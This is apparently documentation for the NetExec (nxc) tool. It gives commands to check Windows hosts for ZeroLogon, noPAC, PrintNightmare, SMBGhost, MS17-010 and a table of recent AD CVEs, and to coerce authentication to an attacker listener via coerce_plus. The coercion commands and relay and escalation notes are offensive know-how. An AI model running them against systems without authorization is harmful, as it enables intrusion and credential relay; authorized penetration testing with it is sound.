---
description: Check if host is vulnerable
---

# Scan for Vulnerabilities

## Scan for Vulnerabilities

When you start your internal pentest, these are the first modules you should try:

#### ZeroLogon

```bash
nxc smb <ip> -u '' -p '' -M zerologon
```

#### noPAC

```bash
nxc smb <ip> -u 'user' -p 'pass' -M nopac
```

{% hint style="warning" %}
You need a credential for noPAC a vulnerability check.
{% endhint %}

#### PrintNightmare

```bash
nxc smb <ip> -u '' -p '' -M printnightmare
```

#### SMBGhost

```bash
nxc smb <ip> -u '' -p '' -M smbghost
```

#### MS17-010 (Not tested outside LAB environment)

```bash
nxc smb <ip> -u '' -p '' -M ms17-010
```

#### Enumerate CVEs

Checks whether a host is still vulnerable to a set of known CVEs by comparing the remote OS build/UBR against known patched UBR values (registry). This does **not** prove the host is exploitable — verify yourself.

Currently supported (from `enum_cve`):

| Identifier | Alias | Notes from module |
| --- | --- | --- |
| CVE-2025-33073 | NTLM Reflection | Relay possible from SMB to any protocol (with signing: other protocols except SMB) |
| CVE-2025-58726 | Ghost SPN | Relay possible from SMB using Ghost SPN for Kerberos reflection |
| CVE-2025-54918 | NTLM MIC Bypass | DC-only; without CVE-2025-33073 only Windows Server 2025 is exploitable |
| CVE-2025-53779 | BadSuccessor | DC-only; escalation to Domain Admin via dMSA Kerberos abuse |
| CVE-2024-49019 | ESC15 / EKUwu | If host is an AD CS / CA server, it may be vulnerable to ESC15 |
| CVE-2026-54121 | Certighost | If host is an AD CS / CA server, it may be vulnerable to Certighost |
| CVE-2026-27912 | ResetNightmare | DC-only; password reset of any account via Kerberos change password abuse |
| CVE-2026-102217 | PetitPotam WebDAV coercion | EFSRPC can coerce to a WebDAV listener; HTTP auth can be relayed to LDAP/LDAPS |
| CVE-2026-118737 | Unsigned NTLM over HTTP | Coerced HTTP auth does not negotiate NTLM signing and can be relayed to LDAP |
| KB5126646 | LDAP Signing Bypass ([CVE-2026-70229](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-70229)) | DC-only; SMB-to-LDAP NTLM relay is possible even when LDAP signature is required. Module filter is still `KB5126646` (October 13, 2026 CU). |

```bash
nxc smb <ip> -u 'user' -p 'pass' -M enum_cve
nxc smb <ip> -u 'user' -p 'pass' -M enum_cve -o CVE=KB5126646
nxc smb <ip> -u 'user' -p 'pass' -M enum_cve -o EXPLOITATION=True
```

| Option | Description | Default |
| --- | --- | --- |
| `CVE` | Filter to one CVE/KB identifier from the list above | `All` |
| `EXPLOITATION` | Also print exploitation detail URLs from the module | `False` |

{% hint style="info" %}
`enum_cve` still matches this check with `-o CVE=KB5126646`. That KB is the October 13, 2026 cumulative update that patches **CVE-2026-70229** (LDAP signing bypass). The module docstring still says "no CVE assigned," but MSRC/SpecterOps track it as CVE-2026-70229.
{% endhint %}

{% hint style="warning" %}
You need a credential for some of the vulnerability checks.
{% endhint %}

Or, try them all at once! Just list each one: `-M zerologon -M printnightmare`

## Scan for Coerce Vulnerabilities

You can check for coerce vulnerabilities such as PetitPotam, DFSCoerce, PrinterBug, MSEven and ShadowCoerce using the coerce\_plus module. You can also use credentials to check for these vulnerabilities. By default the LISTENER ip will be set to localhost, so no traffic will appear on the network.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus
```

If a vulnerability is found, you can set a LISTENER ip to coerce the connection.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o LISTENER=<AttackerIP>
```

To run all exploit methods at once, add the ALWAYS=true option, otherwise it will stop if the underlying RPC connection reports a successful coercion.

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o LISTENER=<AttackerIP> ALWAYS=true
```

You can also check for a specific coerce method by specifying it:

```bash
nxc smb <ip> -u '' -p '' -M coerce_plus -o METHOD=PetitPotam
```

{% hint style="success" %}
Instead of using the `METHOD` option, you can use its short form `M`. Similarly, the argument `LISTENER` can be shortened to `L`.

This also applies to the names of the vulnerabilities when specifying a method.

M=p // Invalid, as both petitpotam and printerbug start with ‘p’ so modules give an error

M=pr // Matches printerbug

M=pe // Matches petitpotam

M=dfs // Matches dfscoerce
{% endhint %}

Check out what other modules are available via `nxc <protocol> -L`
